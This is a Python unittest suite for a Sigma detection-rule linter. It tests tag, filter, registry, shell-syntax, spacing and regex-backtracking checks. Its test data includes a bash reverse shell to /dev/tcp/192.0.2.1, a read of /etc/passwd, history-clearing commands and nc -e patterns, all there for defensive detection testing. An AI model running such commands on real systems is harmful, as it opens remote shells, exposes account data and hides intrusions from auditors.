"""tools/rule_check.py: each check on a rule that breaks it and on one that does not."""

from __future__ import annotations

import contextlib
import io
import re
import shutil
import subprocess
import sys
import tempfile
import unittest
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path
from unittest import mock

import yaml

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))
import rule_check as rc  # noqa: E402

SHELL = {"Image|endswith": ["/sh", "/bash"]}
# Scripts that a shell accepts, and how each ends (rule_check.ending).
SCRIPTS = {
    "nohup /tmp/x &": "&", "nohup /tmp/x >/dev/null 2>&1 &": "&", "cd /tmp; ./x;": "&", "while true; do x; done &": "&",
    "curl x 2>&1": "", "curl x >/dev/null": "", "curl x &>/dev/null": "", "echo x >&2": "", "bash -i >& /dev/tcp/192.0.2.1/1 0>&1": "",
    "echo 'a b'": "", 'echo "it\'s"': "", "echo 'a$(b'": "", 'echo "$(cat "/etc/passwd")"': "", "echo $'it\\'s'": "", "echo '&'": "", "echo \\&": "", "pkill -f 'a|b'": "",
    "kill x # note": "comment", "kill x # it's a note": "comment", "kill x & # note": "comment", "echo a#b": "", "echo '#' x": "",
    "grep x <<< y": "", "grep x <<< 'y z'": "", "cat <<EOF\nx\nEOF": "here-document", "cat <<'E'\nx\nE\nkill 5": "here-document",
    "find / -name x -exec rm {} \\;": "", "(a; b)": "", "(a); b": "", "x=$(id)": "", "x=`id`": "", "echo ${x#y} ${#x}": "", "{ a; b; }": "", "echo do": "", "echo }": "",
    "if a; then b; else c; fi": "", "if { a; }; then { b; }; fi": "", "for x in a b; do echo $x; done | sort": "", "case x in a) b;; *) c;; esac": "", "f() { x; }; f": "",
    "awk '{print $1}' x": "", "a\nb # c\nd": "", "echo a \\\\": "", "[[ -f x && -f y ]] || z": "",
}


def bash() -> str | None:
    """Bash or Git Bash; not the one of Windows, which starts WSL."""
    git = shutil.which("git")
    for x in (shutil.which("bash"), *([str(p / "bin" / "bash.exe") for p in Path(git).parents] if git else [])):
        if x and Path(x).is_file() and not re.search(r"system32|windowsapps", x, re.I):
            return x
    return None


def refused(scripts: list[str]) -> list[str]:
    """The scripts that bash -nc does not accept without a word."""
    loop = """while IFS= read -r -d '' x; do said=$(bash -nc "$x" 2>&1) && [ -z "$said" ] && echo 1 || echo 0; done"""

    def run(some):
        out = subprocess.run([bash(), "-c", loop], input="".join(x + "\0" for x in some).encode(), capture_output=True, check=True).stdout.split()
        assert len(out) == len(some)
        return [x for x, ok in zip(some, out) if ok != b"1"]

    with ThreadPoolExecutor(8) as pool:
        return [x for found in pool.map(run, [scripts[n::8] for n in range(8)]) for x in found]


class Case(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.root = Path(tmp.name)

    def found(self, detection: dict, condition: str = "all of selection*", product: str = "linux", match=(), no_match=(), dataset=None, **top) -> list[dict]:
        name = f"{'win' if product == 'windows' else 'linux'}_a_test"
        rule = {"title": "A", "id": "9823ab98-22b5-4b11-9afb-f8c40571f3e8", "status": "experimental", "description": "Finds it.",
                "references": ["https://a.example/", "https://b.example/"], "tags": ["attack.discovery", "attack.t1082"],
                "logsource": {"product": product, "category": "process_creation"}, "detection": {**detection, "condition": condition}, "level": "medium", **top}
        files = {f"sigma/{name}.yml": rule, f"tests/command_lines/{name}.yml": {"match": [list(x) for x in match], "no_match": [list(x) for x in no_match]},
                 f"datasets/{name}/dataset.yml": dataset or {}}
        for path, data in files.items():
            (self.root / path).parent.mkdir(parents=True, exist_ok=True)
            (self.root / path).write_text(yaml.safe_dump(data, sort_keys=False), encoding="utf-8")
        return rc.problems(self.root, self.root / "sigma" / f"{name}.yml")

    def said(self, check: str, *args, **kw) -> list[tuple[str, str]]:
        return [(x["severity"], x["message"]) for x in self.found(*args, **kw) if x["check"] == check]

    def one(self, severity: str, text: str, said: list[tuple[str, str]]):
        self.assertEqual([s for s, _ in said], [severity], said)
        self.assertIn(text, said[0][1])


class OurRules(unittest.TestCase):
    def test_no_errors(self):
        for p in sorted((ROOT / "sigma").glob("*.yml")):
            with self.subTest(rule=p.stem):
                self.assertEqual([x["message"] for x in rc.problems(ROOT, p) if x["severity"] == "error" and not x["waived"]], [])


class Tags(Case):
    D = {"selection": {"CommandLine|contains": "x"}}

    def test_good_ones(self):
        for tags in (["attack.discovery", "attack.t1082"], ["attack.defense-impairment", "attack.t1222.002", "attack.t1685"],
                     ["attack.discovery", "attack.t1082", "attack.g0032", "attack.s0002", "cve.2026-1"]):
            self.assertEqual(self.said("attack-tags", self.D, tags=tags), [])

    def test_bad_ones(self):
        self.one("error", "add attack.discovery, a tactic of t1082", self.said("attack-tags", self.D, tags=["attack.impact", "attack.t1082"]))
        self.one("error", "attack.t1685 in its place", self.said("attack-tags", self.D, tags=["attack.t1562.001"]))
        self.one("error", "not a technique", self.said("attack-tags", self.D, tags=["attack.t9999"]))
        self.one("error", "with hyphens", self.said("attack-tags", self.D, tags=["attack.initial_access", "attack.discovery", "attack.t1082"]))
        self.one("error", "attack.stealth", self.said("attack-tags", self.D, tags=["attack.defense-evasion", "attack.discovery", "attack.t1082"]))
        self.one("error", "not an ATT&CK tactic", self.said("attack-tags", self.D, tags=["attack.T1082", "attack.discovery", "attack.t1082"]))
        self.one("note", "no ATT&CK technique", self.said("attack-tags", self.D, tags=["attack.discovery"]))

    def test_every_tactic_of_a_technique_is_wanted(self):
        said = self.said("attack-tags", self.D, tags=["attack.persistence", "attack.t1053.003"])
        self.assertEqual({m for _, m in said}, {"add attack.execution, a tactic of t1053.003", "add attack.privilege-escalation, a tactic of t1053.003"})


class Folders(Case):
    def test_a_folder_among_program_names(self):
        d = {"selection": {"CommandLine|contains": "x"}, "selection_a": {"Image|endswith": ["/python3", "/python"]}, "selection_b": {"Image|contains": "/.pyp/"}}
        self.one("note", "/.pyp/ stands in a list of program names", self.said("folder-as-program", d, "selection and (selection_a or selection_b)"))
        self.assertEqual(self.said("folder-as-program", d, "selection and selection_a"), [])
        self.assertEqual(self.said("folder-as-program", d, "selection and selection_b"), [])

    def test_a_folder_alone(self):
        self.one("note", "any program in /dev/shm/", self.said("folder-as-program", {"selection": {"Image|startswith": "/dev/shm/"}}))
        self.one("note", "any program in :\\Users\\Public\\", self.said("folder-as-program", {"selection": {"Image|contains": ":\\Users\\Public\\"}}, product="windows"))

    def test_filters(self):
        def said(f, product="linux", condition="selection and not filter"):
            return self.said("user-folder-filter", {"selection": {"CommandLine|contains": "x"}, "filter": f}, condition, product)

        self.one("error", "/home/<user>/.cache/", said({"CommandLine|contains": "/.cache/"}))
        self.one("error", "/tmp/", said({"CommandLine|re": r"\s/tmp/\S+"}))
        self.one("error", "/tmp/", said({"CommandLine|startswith": "/tmp/"}))  # the program itself is in the folder
        self.one("error", "/tmp/, /var/tmp/", said({"ParentImage|contains": "/tmp/"}))
        self.one("error", "/dev/shm/", said({"CurrentDirectory|startswith": "/dev/shm"}))
        self.one("note", "the rule still finds 'visi-check /tmp/visi-check x'", said({"CommandLine|re": r"\s/tmp/\S+$"}))
        self.one("error", "AppData\\Roaming", said({"Image|contains": "\\AppData\\Roaming\\"}, "windows"))
        self.one("note", "/tmp/build/", said({"Image|startswith": "/tmp/build/"}))
        self.one("note", "Teams", said({"Image|contains": "\\AppData\\Local\\Microsoft\\Teams\\"}, "windows"))
        for fine in ({"Image|startswith": "/usr/bin/"}, {"Image|endswith": "/git", "CommandLine|contains": "/tmp/"}, {"CommandLine|contains": "container_file_t"},
                     {"CommandLine": None}, {"ParentImage": "/tmp/x/agent"}):
            self.assertEqual(said(fine), [], fine)
        self.assertEqual(said({"Image|startswith": "/tmp/"}, condition="selection and filter"), [])

    def test_filters_for_plain_names(self):
        for level, regex, at in (("error", r"/home/\w+/\.cache/", "/home/<user>/.cache/"), ("error", r"/home/[a-z]+/\.cache/", "/home/<user>/.cache/"), ("note", r"\s/tmp/\w+$", "/tmp/")):
            self.one(level, at, self.said("user-folder-filter", {"selection": {"CommandLine|contains": "x"}, "filter": {"CommandLine|re": regex}}, "selection and not filter"))

    def test_filters_that_repeat_the_rule(self):
        def said(f, images=("/python3",), **kw):
            d = {"selection": {"Image|endswith": list(images), "CommandLine|contains": " /home/"}, "filter": f}
            return self.said("user-folder-filter", d, "selection and not filter", **kw)

        self.one("error", "/home/<user>/.cache/", said({"Image|endswith": "/python3", "CommandLine|contains": "/.cache/"}))
        self.one("error", "/home/<user>/.cache/", said({"CommandLine|contains|all": [" /home/", "/.cache/"]}))
        line = [("/usr/bin/python3", "python3 /home/u/x")]
        self.one("error", "/home/<user>/.cache/", said({"Image": "/usr/bin/python3", "CommandLine|contains": "/.cache/"}, match=line))
        for fine in ({"Image|endswith": "/git", "CommandLine|contains": "/.cache/"}, {"Image|endswith": "/python3", "CommandLine|contains": "/.cache/pip/"}, {"Image|endswith": "/python3", "CommandLine|contains": " /home/u/x"}):
            self.assertEqual([x for x in said(fine, match=line) if x[0] == "error"], [], fine)
        for regex in (r"python3\s+/home/[^/]+/\.cache/", r"^python3\s+/home/[^/]+/\.cache/", r"^(/usr/bin/)?python3?\s+/home/[^/]+/\.cache/", r"^\S+\s+/home/[^/]+/\.cache/"):
            self.one("error", "such as 'python3 /home/", said({"CommandLine|re": regex}, match=line))
        self.assertEqual({s for s, _ in said({"CommandLine|startswith": "python3 /tmp/"}, match=line)}, {"note"})
        self.one("error", "/home/<user>/.cache/", said({"CommandLine|contains": "/.cache/"}, ("/perl", "/python3")))

    def test_filters_on_one_of_several_alternatives(self):
        self.one("note", "the rule still finds 'perl /home/", self.said("user-folder-filter", {
            "selection": {"Image|endswith": ["/perl", "/python3"], "CommandLine|contains": " /home/"}, "filter": {"Image|endswith": "/python3", "CommandLine|contains": "/.cache/"}}, "selection and not filter"))
        self.one("note", "--exec", self.said("user-folder-filter", {
            "selection": {"Image|endswith": "/tool", "CommandLine|contains": ["--dry-run", "--exec"]}, "filter": {"CommandLine|contains|all": ["--dry-run", "/tmp/"]}}, "selection and not filter",
            match=[("/usr/bin/tool", "tool --exec /tmp/evil")]))
        self.one("note", "the rule still finds 'nc /tmp/", self.said("user-folder-filter", {
            "selection": {"Image|endswith": ["/nc", "/socat", "/curl", "/tar"], "CommandLine|contains": "/tmp/"}, "filter": {"Image|endswith": "/tar", "CommandLine|contains": "/tmp/"}}, "selection and not filter"))

    def test_a_line_with_a_second_path(self):
        cache = {"filter": {"CommandLine|re": r"^\S+\s+/home/[^/]+/\.cache/"}}
        for asked in ({"CommandLine|re": r"^\S+\s+/home/"}, {"CommandLine|contains": " /home/"}, {}):
            for line in ("python3 /home/u/x", "python3 /home/u/x --log /var/log/x", "python3 /home/u/x /home/u/y", "python3 /home/u/x > /dev/null"):
                said = self.said("user-folder-filter", {"selection": {"Image|endswith": "/python3", **asked}, **cache}, "selection and not filter", match=[("/usr/bin/python3", line)])
                self.one("error", "/home/<user>/.cache/", said)
        d = {"selection": {"Image|endswith": "/tool", "CommandLine|re": "--(out|in)"}, "filter": {"CommandLine|re": r"--out\s+/tmp/"}}
        lines = [("/usr/bin/tool", "tool --out /opt/a --in /opt/b"), ("/usr/bin/tool", "tool --in /tmp/b")]
        self.one("note", "the rule still finds 'tool --in /tmp/", self.said("user-folder-filter", d, "selection and not filter", match=lines))
        d = {"selection": {"Image|endswith": "/cp", "CommandLine|re": r"\s/home/"}, "filter": {"CommandLine|re": r"^cp\s+/home/[^/]+/\.cache/"}}
        self.one("note", "the rule still finds 'cp /etc/x /home/", self.said("user-folder-filter", d, "selection and not filter", match=[("/usr/bin/cp", "cp /etc/x /home/u/y")]))

    def test_two_filters_that_together_leave_nothing(self):
        d = {"selection": {"Image|endswith": ["/perl", "/python3"], "CommandLine|contains": "-x"}, "filter_a": {"Image|endswith": "/perl", "CommandLine|contains": " /tmp/"}, "filter_b": {"Image|endswith": "/python3", "CommandLine|contains": " /tmp/"}}
        self.assertEqual([s for s, _ in self.said("user-folder-filter", d, "selection and not filter_a and not filter_b")], ["error", "error"])

    def test_a_filter_on_a_rule_that_is_a_regex(self):
        d = {"selection": {"CommandLine|re": r"^python3\s+(-u\s+)?/\S+$"}, "filter": {"CommandLine|contains": "/.cache/"}}
        self.one("note", "no match line shows", self.said("user-folder-filter", d, "selection and not filter"))
        self.one("error", "/home/<user>/.cache/", self.said("user-folder-filter", d, "selection and not filter", match=[("/usr/bin/python3", "python3 -u /home/u/x")]))


class Registry(Case):
    """registry_set and file_event rules."""
    REG, FILE = {"product": "windows", "category": "registry_set"}, {"product": "windows", "category": "file_event"}

    def hive(self, detection: dict, condition: str = "all of selection*"):
        return self.said("registry-hive", detection, condition, "windows", logsource=self.REG)

    def test_a_key_without_its_hive(self):
        for d in ({"TargetObject|contains": "\\CurrentVersion\\Run\\"}, {"TargetObject|endswith": ["\\Winlogon\\Shell", "\\Winlogon\\Userinit"]}, {"TargetObject|re": r"\\CurrentVersion\\Run(Once)?\\"},
                  {"TargetObject|re": r"^.*\\Run\\"}, {"TargetObject|contains": "\\MyHKCU\\"}, {"Details|contains": "reg add HKCU\\Software"}):
            with self.subTest(d):
                self.assertEqual(self.hive({"selection": d}), [])

    def test_a_hive_that_sysmon_never_writes(self):
        for d in ({"TargetObject|contains": "HKCU\\Software\\x"}, {"TargetObject|startswith": "HKEY_LOCAL_MACHINE\\x"}, {"TargetObject": "hkcu\\x"}, {"TargetObject|re": r"HKEY_USERS\\.*\\Run"}):
            with self.subTest(d):
                self.one("error", "Sysmon never writes " + str(next(iter(d.values()))).split("\\")[0], self.hive({"selection": d}))
        self.one("error", "Sysmon has HKCR for machine-wide classes only", self.hive({"selection": {"TargetObject|startswith": "HKCR\\ms-settings\\"}}))
        # in a filter too: it leaves out nothing
        self.one("error", "Sysmon never writes HKCU", self.hive({"selection": {"TargetObject|contains": "\\Run\\"}, "filter": {"TargetObject|startswith": "HKCU\\"}}, "selection and not filter"))

    def test_the_start_of_the_path(self):
        for d in ({"TargetObject|startswith": "HKLM\\SOFTWARE\\"}, {"TargetObject": "HKU\\S-1-5-18\\x"}, {"TargetObject|re": r"^HKU\\.*\\Run"}, {"TargetObject|startswith": "\\CurrentVersion\\"}):
            with self.subTest(d):
                self.one("error", "must stand at the start of TargetObject", self.hive({"selection": d}))
        self.assertEqual(self.hive({"selection": {"TargetObject|contains": "\\Run\\"}, "filter": {"TargetObject|startswith": "HKLM\\SOFTWARE\\x"}}, "selection and not filter"), [])
        self.one("note", "is for one hive only", self.hive({"selection": {"TargetObject|contains": "HKLM\\SYSTEM\\"}}))

    def test_filters_on_a_folder(self):
        run = {"selection": {"TargetObject|contains": "\\Run\\"}}
        self.one("error", "a filter on Details leaves out everything the rule finds in", self.said("user-folder-filter", {**run, "filter": {"Details|contains": "\\AppData\\"}}, "selection and not filter", "windows", logsource=self.REG))
        self.assertEqual(self.said("user-folder-filter", {**run, "filter": {"Details|startswith": "C:\\Program Files\\"}}, "selection and not filter", "windows", logsource=self.REG), [])
        script = {"selection": {"TargetFilename|endswith": [".vbs", ".bat"]}}
        self.one("error", "a filter on TargetFilename leaves out everything the rule finds in", self.said("user-folder-filter", {**script, "filter": {"TargetFilename|contains": "\\ProgramData\\"}}, "selection and not filter", "windows", logsource=self.FILE))
        self.assertEqual(self.said("user-folder-filter", {**script, "filter": {"TargetFilename|startswith": "C:\\Windows\\WinSxS\\"}}, "selection and not filter", "windows", logsource=self.FILE), [])

    def test_a_command_in_the_data(self):
        self.one("note", "cmd /c", self.said("single-space", {"selection": {"Details|re": r"cmd /c"}}, product="windows", logsource=self.REG))

    def test_no_command_lines_are_wanted(self):
        self.assertEqual([x for x in self.found({"selection": {"TargetObject|contains": "\\Run\\", "Details|contains": "\\AppData\\"}}, product="windows", logsource=self.REG) if x["severity"] == "error"], [])


class Shells(Case):
    def test_a_builtin_without_a_shell(self):
        self.one("note", "a shell runs kill itself", self.said("shell-builtin", {"selection": {"Image|endswith": ["/pkill", "/kill"]}}))
        self.assertEqual(self.said("shell-builtin", {"selection": {"Image|endswith": ["/pkill", "/kill"]}, "other": SHELL}, "selection or other"), [])
        self.assertEqual(self.said("shell-builtin", {"selection": {"Image|endswith": "/pkill"}}), [])
        self.assertEqual(self.said("shell-builtin", {"selection": {"Image|endswith": "/kill"}}, description="Not covered: the kill builtin of a shell."), [])

    def shell(self, regex, *lines):
        return self.said("shell-variants", {"selection": {**SHELL, "CommandLine|re": regex}}, match=[("/usr/bin/sh", x) for x in lines])

    def test_narrow_boundaries(self):
        said = self.shell(r"(^|[\s/;&|])vmware\s+-vl?(\s|;|$)", "sh -c vmware -v 2>/dev/null")
        self.assertEqual([s for s, _ in said], ["error", "note"], said)
        self.assertIn("$(vmware -v 2>/dev/null)", said[0][1])
        self.assertIn("'sh -c echo vmware -v' matches too", said[1][1])

    def test_wide_boundaries(self):
        wide = r"(\s-c\s|([;&|({\x60\n]|#012)|\s(sudo|nohup)\s)[\s\x22\x27]*(-\S+\s+)*vmware\s+-v([\s;&|)\x60\x22\x27]|$)"
        self.assertEqual(self.shell(wide, "sh -c x=$(vmware -v)", "bash -lc cd /tmp; vmware -v | head -1"), [])
        self.assertIn("with two spaces", self.shell(wide.replace(r"vmware\s+-v", "vmware -v"), "sh -c vmware -v")[0][1])

    def test_a_script_of_several_lines(self):
        regex = r"(\s-c\s|[;&|({\x60%s]%s)[ \x22\x27]*vmware\s+-v([\s;&|)\x60\x22\x27]|$)"
        line = "sh -c vmware -v | cat"
        self.one("error", r"but 1 other ways to write it do not, such as 'sh -c true\nvmware -v | cat'", self.shell(regex % ("", ""), line))
        self.one("note", "'sh -c true#012vmware -v | cat' does not match", self.shell(regex % (r"\n", ""), line))
        self.assertEqual(self.shell(regex % (r"\n", "|#012"), line), [])

    def test_a_grep_pattern_with_an_alternative(self):
        wide = r"(\s-c\s|([;&|({\x60\n]|#012)|\s(sudo|nohup)\s)[\s\x22\x27]*(-\S+\s+)*vmware\s+-v([\s;&|)\x60\x22\x27]|$)"
        self.one("note", "grep -E 'x|vmware -v' /var/log/syslog", self.shell(wide, "sh -c 'vmware -v'"))

    def test_commands_that_only_a_shell_can_run(self):
        for line in ("unset HISTFILE", "history -c", "export HISTFILE=/dev/null", "compgen -c", "mapfile x", "readarray x", "dirs -c", "complete -p", "bind -x", "caller 0", "suspend -f",
                     "times", "getopts x y", "logout", "[[ -f x ]]", "> /var/log/x", "2> /var/log/x"):
            regex = r"(\s-c\s+|([;&|({\x60\n]|#012)\s*)[\x22\x27]?" + re.escape(line).replace(r"\ ", r"\s+") + r"([\s;&|)\x60\x22\x27]|$)"
            self.assertEqual([x for x in self.shell(regex, f"bash -c {line}") if x[0] == "error"], [], line)
        self.one("error", "sudo pkill x", [x for x in self.shell(r"(\s-c\s+|([;&|({\x60\n]|#012)\s*)[\x22\x27]?pkill\s+x([\s;&|)\x60\x22\x27]|$)", "bash -c pkill x") if x[0] == "error"])

    def test_a_command_in_the_background(self):
        regex = r"(\b|#012)(nohup|setsid)\s+[\x22\x27]?/tmp/\S+(\s[^;|]*)?[^&>\s]?\s*(?<![&>])&(?![&>\d])"
        self.assertEqual(self.shell(regex, "sh -c nohup /tmp/x &", "sh -c nohup /tmp/x >/dev/null 2>&1 &"), [])
        self.one("error", "'sh -c nohup /tmp/x & true'", self.shell(r"nohup\s+/tmp/x\s+&[)\x60\x22\x27]?$", "sh -c nohup /tmp/x &"))

    def test_how_a_script_ends(self):
        for script, how in SCRIPTS.items():
            self.assertEqual(rc.ending(script), how, script)
        for script in ("a &&", "a |", "a |&", "a >", "a && # b", "echo 'x", 'echo "x', "echo $(x", "echo `x", "(a", "{ a; b;", "if a; then b", "if a; then", "while a; do b;", "a \\", "# a"):
            self.assertEqual(rc.ending(script), "open", script)
        self.one("note", "a shell does not accept its script", self.shell(r"vmware\s+-v", "sh -c vmware -v &&"))

    @unittest.skipUnless(bash(), "no bash")
    def test_a_shell_accepts_every_form(self):
        self.assertEqual(refused(list(SCRIPTS)), [])
        self.assertEqual(refused(["a &;true", "a &&&true"]), ["a &;true", "a &&&true"])  # what the check once wrote
        lines = [x for name in ("linux_competing_cryptominer_purge", "linux_shell_vmware_esxi_version_check") for x in rc.Rule(ROOT, ROOT / "sigma" / f"{name}.yml").lines]
        ours = [found[1] for e, want in lines if want and (found := rc.script_of(e))]
        self.assertTrue(ours)
        self.assertEqual([x for x in ours if rc.ending(x) == "open"], [])
        self.assertEqual(refused(list(dict.fromkeys(y for x in [*SCRIPTS, *ours[:3]] for y in rc.boundary_variants(x)))), [])

    def test_a_shell_branch_needs_a_line(self):
        self.one("error", "has no match line for one", self.shell(r"\svmware\s"))
        self.assertEqual(self.said("shell-variants", {"selection": {"Image|endswith": "/vmware"}}), [])

    def test_a_shell_is_found_by_trying_it(self):
        def said(image, command=True, **kw):
            return self.said("shell-variants", {"selection": {**image, **({"CommandLine|contains": "vmware"} if command else {})}}, match=[("/usr/bin/vmware", "vmware -v")], **kw)

        for image in ({"Image|re": "/(ba|da)?sh$"}, {"Image|endswith": "sh"}, {"Image|endswith": "bash"}, {"Image|contains": "bash"}, {"Image|contains": "/bash"}, {"Image": "/bin/sh"}, SHELL):
            self.one("error", "has no match line for one", said(image))
            self.assertEqual(said(image, command=False), [], image)  # nothing on the command line: no line could show anything
        for image in ({"Image|startswith": "/usr/bin/"}, {"Image|re": "^/(usr/)?bin/[a-z]+$"}, {"Image|contains": "python"}, {}):
            self.assertEqual(said(image), [], image)

    def test_a_shell_line_that_is_not_a_command(self):
        d = {"selection": {**SHELL, "CommandLine|endswith": " -i"}}
        self.one("note", "is an sh -c line", self.said("shell-variants", d, match=[("/usr/bin/bash", "bash -i")]))

    def test_lines_with_other_fields(self):
        d = {"selection": {"ParentImage|endswith": ["/nginx", "/apache2"], **SHELL, "CommandLine|contains": "curl"}}
        nginx = {"ParentImage": "/usr/sbin/nginx"}
        lines = {"match": [("/usr/bin/bash", "bash -c curl x", nginx)], "no_match": [("/usr/bin/bash", "bash -c 'curl x'", {"ParentImage": "/usr/sbin/sshd"}), ("/usr/bin/bash", "bash -c 'curl x'")]}
        self.assertEqual([x for x in self.found(d, **lines) if x["check"] == "command-lines" or x["severity"] == "error"], [])
        d = {"selection": {"ParentImage|endswith": "/nginx", **SHELL, "CommandLine|re": r"\scurl\s"}}
        self.one("error", "'bash -c true;curl x'", [x for x in self.said("shell-variants", d, **lines) if x[0] == "error"])  # the variants keep the field
        self.one("error", "must be [image, command line]", self.said("readable", d, match=[("/usr/bin/bash", "bash", "x")]))

    def test_the_script_of_a_line(self):
        def script(image, line):
            return rc.script_of({"Image": image, "CommandLine": line})

        self.assertEqual(script("/usr/bin/dash", "sh -c 'pkill x'"), ("sh -c ", "pkill x"))
        self.assertEqual(script("/usr/bin/bash", "bash -x -lc a 'b' 'c'"), ("bash -x -lc ", "a 'b' 'c'"))
        self.assertEqual(script("/usr/bin/dash", "sh -c -- pkill x"), ("sh -c -- ", "pkill x"))  # glibc's system()
        self.assertEqual(script("/usr/bin/busybox", "busybox sh -c id"), ("busybox sh -c ", "id"))
        self.assertIsNone(script("/usr/bin/bash", "bash /opt/skill -c x"))
        self.assertIsNone(script("/usr/bin/python3", "python3 -c x"))
        self.assertEqual(rc.doubled("a b 'c d' e"), "a  b  'c d'  e")
        self.assertEqual(rc.text_variants("a -v | b"), [])


class Lines(Case):
    def spaces(self, regex, **kw):
        return self.said("single-space", {"selection": {"CommandLine|re": regex}}, **kw)

    def test_one_space(self):
        self.one("note", "'vmware -v'", self.spaces(r"(^|\s)vmware -vl?(\s|$)"))
        self.one("note", "'run -a'", self.spaces(r"\srun (-a|-b)\s"))
        self.one("note", "'net user'", self.spaces(r"\bnet user\s"))
        for fine in (r"vmware\s+-v", r"a +-v", r"[ \t]-v", r" -v ", r"C:\\Program Files\\x", r"x.* -v",
                     r"(^|\s)-v([\s;]|$)", r"\s(-o|--url)(=|\s+)\S+:3333", r"^\S+\s+(-\S+\s+)*x$", r"[;&|\s]kill\s+-9[;&|\s]", r"a\s(\s*)-v", r"^\s-v", r"\skill[^/]*\s-9",
                     r"\s-c\s[\x22\x27]?\s*curl", r"foo\s\x22?\s*-v", r"foo(\s|\s+)-v", r"nc\s+-e(\s\S+)?", r"(\s-\w+)*\s+--exec"):
            self.assertEqual(self.spaces(fine), [], fine)

    def test_one_space_whatever_stands_before_it(self):
        miner = r"\s(-o|--url)[= ]\S+:(3333|4444)(\s|/|$)"  # our miner rule before its review
        for regex, said in ((miner, "'-o "), (r"\s(-o|--url) \S+:3333", "'-o "), (r"\S+ -o \S+:3333", " -o'"), (r"powershell(\.exe)? -enc", "'powershell -enc'"),
                            (r"(pkill|killall) -9 xmrig", "'pkill -9'"), (r"vmware\s-v", "'vmware -v'"), (r"vmware[\s\x22]-v", "'vmware -v'"), (r"(a |b )-v", "'a -v'"),
                            (r"^\S+\s+(-\S+ )*x$", "'-")):
            found = self.spaces(regex)
            self.assertEqual({s for s, _ in found}, {"note"}, (regex, found))
            self.assertIn(said, " ".join(m for _, m in found))
        self.one("note", "rundll32.exe /x", self.said("single-space", {"selection": {"CommandLine|re": r"rundll32\.exe [/-]x"}}, product="windows"))
        self.one("note", "cmd /c", self.said("single-space", {"selection": {"CommandLine|re": r"cmd /c"}}, product="windows"))

    def test_folders_in_the_command_line(self):
        d = {"selection": {"CommandLine|re": r"\s(/tmp|/var/tmp)/"}}
        self.one("note", "/tmp, /var/tmp", self.said("relative-path", d))
        self.assertEqual(self.said("relative-path", d, description="Not covered: a relative path."), [])
        self.assertEqual(self.said("relative-path", {**d, "other": {"CurrentDirectory|startswith": "/tmp"}}, "selection or other"), [])
        self.one("note", "/dev/shm/", self.said("relative-path", {"selection": {"CommandLine|contains": " /dev/shm/"}}))
        self.assertEqual(self.said("relative-path", {"selection": {"CommandLine|contains": ["stratum+tcp://", "/etc/passwd"]}}), [])

    def test_references(self):
        d = {"selection": {"CommandLine|contains": "x"}}
        self.one("note", "1 reference;", self.said("single-reference", d, references=["https://a.example/"]))
        self.assertEqual(self.said("single-reference", d), [])

    def test_a_github_link_names_the_full_commit(self):
        d = {"selection": {"Image|endswith": "/x"}}
        file, full = "https://github.com/a/b/blob/{}/c.cs", "0123456789abcdef0123456789abcdef01234567"
        for ref in ("master", "v7.5.0", "3516021", full + "0"):
            self.one("error", "full 40-character commit", self.said("github-links", d, references=[file.format(ref)]))
        self.assertEqual(self.said("github-links", d, references=[file.format(full), "https://github.com/a/b", "https://github.com/a/b/pull/1", "https://a.example/blob/main/x"]), [])

    def test_command_lines(self):
        d = {"selection": {"CommandLine|contains": "x"}}
        self.one("error", "no match and no no_match line", self.said("command-lines", d))
        self.one("error", "no no_match line", self.said("command-lines", d, match=[("/a", "a x")]))
        self.one("error", "no match line", self.said("command-lines", d, no_match=[("/a", "a b")]))
        self.assertEqual(self.said("command-lines", {"selection": {"Image|endswith": "/x"}}), [])
        waived = self.found(d, dataset={"check_waivers": {"command-lines": "the lines cannot be written down"}})
        self.assertEqual([x["waived"] for x in waived if x["check"] == "command-lines"], ["the lines cannot be written down"])
        self.assertEqual(self.said("command-lines", d, match=[("/a", "a x")], no_match=[("/a", "a b")]), [])
        said = self.said("command-lines", d, match=[("/a", "a b")], no_match=[("/a", "a x")])
        self.assertEqual(said, [("error", "'a b' is a match line and does not match"), ("error", "'a x' is a no_match line and matches")])

    def test_backtracking(self):
        old = r"^\S+\s+((-[WX]\s+[^\s/]\S*|-[A-Za-z]+)\s+)*(/home/[^/\s]+)/x$"  # the first version of our Python rule
        with mock.patch.object(rc, "SECONDS", 1):
            self.one("error", "did not finish", self.said("regex-backtracking", {"selection": {"CommandLine|re": old}}, match=[("/usr/bin/python3", "python3 -W ignore /home/u/x")]))
        self.assertEqual(self.said("regex-backtracking", {"selection": {"CommandLine|re": r"^\S+\s+(-\S+\s+)*x$"}}), [])

    def test_backtracking_without_a_line_that_shows_it(self):
        with mock.patch.object(rc, "SECONDS", 0.5):
            for regex, line in ((r"^\S+\s+((-[WX]\s+[^\s/]\S*|-[A-Za-z]+)\s+)*(/home/[^/\s]+)/x$", "python3 /home/u/x"),
                                (r"tool\s+run\s+now\s+(-[bBdEiOq]\s+\S+\s+|-\w+\s+)*x$", "tool run now x"), (r"tool(\s+--\w{3,}(=\S+)?|\s+\S+)*\s+x$", "tool x")):
                self.one("error", "did not finish", self.said("regex-backtracking", {"selection": {"CommandLine|re": regex}}, match=[("/x", line)]))

    def test_a_regex_that_hangs_on_its_own_line(self):
        d = {"selection": {"CommandLine|re": r"xtool(\s+(-\w+|\S+)+)*\s+--wipe$"}}
        lines = {"match": [("/x", "xtool --wipe")], "no_match": [("/x", "xtool --config-file-name-long /srv/data/averylongdirectoryname/file.conf --wiped")]}
        with mock.patch.object(rc, "SECONDS", 0.5):
            self.assertEqual([(x["check"], x["severity"]) for x in self.found(d, **lines)], [("regex-backtracking", "error")])
            self.one("error", "on 'xtool --config", self.said("regex-backtracking", d, **lines))
            self.one("error", "on 'xtool --config", self.said("regex-backtracking", {**d, "filter": {"Image|startswith": "/opt/"}}, "selection and not filter", **lines))
            waived = self.found(d, dataset={"check_waivers": {"regex-backtracking": "no engine of ours backtracks"}}, **lines)
            self.assertIn("command-lines", {x["check"] for x in waived if x["severity"] == "error" and not x["waived"]})  # the lines are still not tested

    def test_backtracking_on_digits_and_brackets(self):
        with mock.patch.object(rc, "SECONDS", 0.5):
            for regex in (r"(\d+\.?)+x", r"(\d+\.?)+:3333", r"(\(+)+x", r"([({]+\s*)+vmware", r"(/+)+x", r"(\n+)+x"):
                self.one("error", "did not finish", self.said("regex-backtracking", {"selection": {"CommandLine|re": regex}}, match=[("/x", "x -o 192.0.2.1:3333")]))

    def test_a_slow_start_is_not_a_slow_regex(self):
